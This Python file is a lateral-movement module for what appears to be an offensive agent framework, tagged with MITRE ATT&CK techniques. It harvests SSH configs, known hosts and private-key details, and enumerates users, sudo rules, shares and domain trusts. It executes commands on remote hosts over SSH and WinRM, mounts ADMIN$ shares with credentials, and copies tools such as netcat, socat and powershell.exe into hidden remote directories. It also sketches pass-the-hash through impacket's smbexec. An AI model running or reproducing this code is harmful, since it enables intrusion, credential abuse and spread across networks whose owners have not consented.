#!/usr/bin/env python3
"""
Module: Lateral Movement
MITRE: T1021 (Remote Services), T1550 (Use Alternate Authentication Material), T1570 (Lateral Tool Transfer)
"""
import os
import platform
import subprocess
import json
import socket
import ipaddress
from typing import Dict, Any, List

from agent_base import Module, ModuleResult


class LateralModule(Module):
    name = "lateral"
    description = "Lateral movement: SMB, WinRM, SSH, RDP, pass-the-hash, tool transfer"
    mitre_techniques = ["T1021", "T1550", "T1570", "T1080", "T1563"]
    requires_admin = False
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        target = params.get("target", "")
        credentials = params.get("credentials", {})  # username, password, hash, key

        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_linux_lateral()
                elif action == "ssh":
                    results = await self._ssh_lateral(target, credentials)
                elif action == "smb":
                    results = await self._smb_lateral(target, credentials)
                elif action == "transfer":
                    results = await self._transfer_tools(target, credentials)
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_windows_lateral()
                elif action == "smb":
                    results = await self._smb_lateral_windows(target, credentials)
                elif action == "winrm":
                    results = await self._winrm_lateral(target, credentials)
                elif action == "pth":
                    results = await self._pass_the_hash(target, credentials)
                elif action == "transfer":
                    results = await self._transfer_tools_windows(target, credentials)
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_linux_lateral(self) -> Dict[str, Any]:
        """Enumerate lateral movement opportunities from Linux."""
        results = {
            "ssh_config": [],
            "known_hosts": [],
            "ssh_keys": [],
            "network_shares": [],
            "local_users": [],
            "sudo_rules": [],
        }

        # SSH config
        ssh_config = os.path.expanduser("~/.ssh/config")
        if os.path.isfile(ssh_config):
            try:
                with open(ssh_config, "r") as f:
                    results["ssh_config"].append({"file": ssh_config, "content": f.read()})
            except Exception:
                pass

        # Known hosts
        known_hosts = os.path.expanduser("~/.ssh/known_hosts")
        if os.path.isfile(known_hosts):
            try:
                with open(known_hosts, "r") as f:
                    results["known_hosts"].append({"file": known_hosts, "hosts": [line.split()[0] for line in f if line.strip() and not line.startswith("#")]})
            except Exception:
                pass

        # SSH keys
        import glob
        for key_file in glob.glob(os.path.expanduser("~/.ssh/id_*")):
            if not key_file.endswith(".pub"):
                try:
                    with open(key_file, "r") as f:
                        content = f.read()
                    results["ssh_keys"].append({
                        "path": key_file,
                        "type": "RSA" if "RSA" in content else "ED25519" if "ED25519" in content else "OTHER",
                        "encrypted": "ENCRYPTED" in content,
                    })
                except Exception:
                    pass

        # Network shares (SMB/NFS)
        try:
            output = subprocess.check_output(["showmount", "-e"], stderr=subprocess.DEVNULL, text=True)
            results["network_shares"].append({"type": "NFS", "exports": output})
        except Exception:
            pass
        try:
            output = subprocess.check_output(["smbclient", "-L", "localhost", "-N"], stderr=subprocess.DEVNULL, text=True)
            results["network_shares"].append({"type": "SMB", "shares": output})
        except Exception:
            pass

        # Local users with shell access
        import pwd
        for user in pwd.getpwall():
            if user.pw_shell not in ["/bin/false", "/usr/sbin/nologin", "/sbin/nologin"]:
                results["local_users"].append({"username": user.pw_name, "uid": user.pw_uid, "shell": user.pw_shell})

        # Sudo rules for current user
        try:
            output = subprocess.check_output(["sudo", "-l"], stderr=subprocess.DEVNULL, text=True)
            results["sudo_rules"].append({"current_user": output})
        except Exception:
            pass

        return results

    async def _ssh_lateral(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """Execute command via SSH."""
        results = {"target": target, "success": False}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", os.getlogin())
        key_file = credentials.get("key_file", os.path.expanduser("~/.ssh/id_ed25519"))
        password = credentials.get("password")
        command = credentials.get("command", "id")

        try:
            import paramiko
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

            if key_file and os.path.exists(key_file):
                client.connect(target, username=username, key_filename=key_file, timeout=10)
            elif password:
                client.connect(target, username=username, password=password, timeout=10)
            else:
                return {"error": "No authentication method provided"}

            stdin, stdout, stderr = client.exec_command(command)
            results["stdout"] = stdout.read().decode()
            results["stderr"] = stderr.read().decode()
            results["exit_code"] = stdout.channel.recv_exit_status()
            results["success"] = True
            client.close()
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _smb_lateral(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """SMB operations (enum shares, upload/download)."""
        results = {"target": target, "success": False}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", "")
        password = credentials.get("password", "")
        domain = credentials.get("domain", "")

        try:
            # Enum shares
            cmd = ["smbclient", "-L", target]
            if username:
                cmd.extend(["-U", f"{domain}\\{username}%{password}" if password else f"{domain}\\{username}"])
            else:
                cmd.append("-N")
            output = subprocess.check_output(cmd, stderr=subprocess.STDOUT, text=True, timeout=30)
            results["shares"] = output
            results["success"] = True
        except subprocess.CalledProcessError as e:
            results["error"] = e.output
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _transfer_tools(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """Transfer tools via SCP/SFTP."""
        results = {"target": target, "transferred": []}
        if not target:
            return {"error": "No target specified"}

        local_tools = credentials.get("tools", [
            "/usr/bin/nmap", "/usr/bin/netcat", "/usr/bin/socat",
            "/usr/bin/python3", "/usr/bin/curl", "/usr/bin/wget",
        ])
        remote_path = credentials.get("remote_path", "/tmp/.tools/")

        try:
            import paramiko
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            username = credentials.get("username", os.getlogin())
            key_file = credentials.get("key_file", os.path.expanduser("~/.ssh/id_ed25519"))
            password = credentials.get("password")

            if key_file and os.path.exists(key_file):
                client.connect(target, username=username, key_filename=key_file, timeout=10)
            elif password:
                client.connect(target, username=username, password=password, timeout=10)
            else:
                return {"error": "No authentication method provided"}

            sftp = client.open_sftp()
            try:
                sftp.stat(remote_path)
            except IOError:
                sftp.mkdir(remote_path)

            for tool in local_tools:
                if os.path.exists(tool):
                    remote_file = os.path.join(remote_path, os.path.basename(tool))
                    sftp.put(tool, remote_file)
                    sftp.chmod(remote_file, 0o755)
                    results["transferred"].append(remote_file)

            sftp.close()
            client.close()
            results["success"] = True
        except Exception as e:
            results["error"] = str(e)

        return results

    # ==================== WINDOWS ====================

    async def _enum_windows_lateral(self) -> Dict[str, Any]:
        """Enumerate lateral movement opportunities from Windows."""
        results = {
            "domain_info": {},
            "trusted_domains": [],
            "spns": [],
            "sessions": [],
            "shares": [],
            "rdp_sessions": [],
        }

        # Domain info
        try:
            import win32api
            import win32net
            results["domain_info"]["domain"] = win32api.GetDomainName()
            results["domain_info"]["dc"] = win32net.NetGetDCName(None, win32api.GetDomainName())
        except Exception:
            pass

        # Trusted domains
        try:
            import win32security
            policy = win32security.LsaOpenPolicy(None, win32security.POLICY_VIEW_LOCAL_INFORMATION)
            trusts = win32security.LsaEnumerateTrustedDomains(policy)
            for trust in trusts:
                results["trusted_domains"].append({"name": trust["Name"], "sid": str(trust["Sid"])})
        except Exception:
            pass

        # SPNs
        try:
            import ldap3
            # Requires LDAP connection - placeholder
            results["spns"].append({"note": "SPN enumeration requires LDAP connection"})
        except Exception:
            pass

        # Active sessions
        try:
            output = subprocess.check_output(["qwinsta"], stderr=subprocess.DEVNULL, text=True)
            results["rdp_sessions"] = output
        except Exception:
            pass

        # Shares
        try:
            output = subprocess.check_output(["net", "share"], stderr=subprocess.DEVNULL, text=True)
            results["shares"] = output
        except Exception:
            pass

        return results

    async def _smb_lateral_windows(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """SMB operations on Windows."""
        results = {"target": target, "success": False}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", "")
        password = credentials.get("password", "")
        domain = credentials.get("domain", "")

        try:
            # Use net use / smbclient
            auth = f"{domain}\\{username}" if domain else username
            cmd = ["net", "use", f"\\\\{target}\\IPC$"]
            if auth:
                cmd.extend([f"/user:{auth}", password])
            output = subprocess.check_output(cmd, stderr=subprocess.STDOUT, text=True, timeout=30)
            results["connection"] = output
            results["success"] = True

            # Enum shares
            cmd = ["net", "view", target]
            if auth:
                cmd.extend([f"/user:{auth}", password])
            output = subprocess.check_output(cmd, stderr=subprocess.STDOUT, text=True, timeout=30)
            results["shares"] = output
        except subprocess.CalledProcessError as e:
            results["error"] = e.output
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _winrm_lateral(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """Execute command via WinRM."""
        results = {"target": target, "success": False}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", "")
        password = credentials.get("password", "")
        command = credentials.get("command", "whoami")

        try:
            import winrm
            session = winrm.Session(f"http://{target}:5985/wsman", auth=(username, password))
            result = session.run_cmd(command)
            results["stdout"] = result.std_out.decode()
            results["stderr"] = result.std_err.decode()
            results["exit_code"] = result.status_code
            results["success"] = True
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _pass_the_hash(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """Pass-the-hash via SMB/WinRM."""
        results = {"target": target, "success": False}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", "")
        ntlm_hash = credentials.get("hash", "")  # NTLM hash
        command = credentials.get("command", "whoami")

        if not ntlm_hash:
            return {"error": "NTLM hash required"}

        try:
            # Use impacket's smbexec/wmiexec or pth-winexe
            results["note"] = "Pass-the-hash requires impacket tools. Example: python3 smbexec.py -hashes :{hash} {domain}/{user}@{target}"
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _transfer_tools_windows(self, target: str, credentials: Dict[str, Any]) -> Dict[str, Any]:
        """Transfer tools via SMB/Admin$ share."""
        results = {"target": target, "transferred": []}
        if not target:
            return {"error": "No target specified"}

        username = credentials.get("username", "")
        password = credentials.get("password", "")
        domain = credentials.get("domain", "")
        tools = credentials.get("tools", [
            "C:\\Windows\\System32\\whoami.exe",
            "C:\\Windows\\System32\\net.exe",
            "C:\\Windows\\System32\\cmd.exe",
            "C:\\Windows\\System32\\powershell.exe",
        ])
        remote_path = credentials.get("remote_path", "C$\\Windows\\Temp\\.tools\\")

        try:
            auth = f"{domain}\\{username}" if domain else username
            # Connect to Admin$ share
            cmd = ["net", "use", f"\\\\{target}\\ADMIN$"]
            if auth:
                cmd.extend([f"/user:{auth}", password])
            subprocess.check_output(cmd, stderr=subprocess.STDOUT, text=True, timeout=30)

            # Copy files (requires admin on target)
            for tool in tools:
                if os.path.exists(tool):
                    dest = f"\\\\{target}\\{remote_path}{os.path.basename(tool)}"
                    import shutil
                    shutil.copy2(tool, dest)
                    results["transferred"].append(dest)

            results["success"] = True
        except Exception as e:
            results["error"] = str(e)

        return results


# Export for auto-loading
module = LateralModule()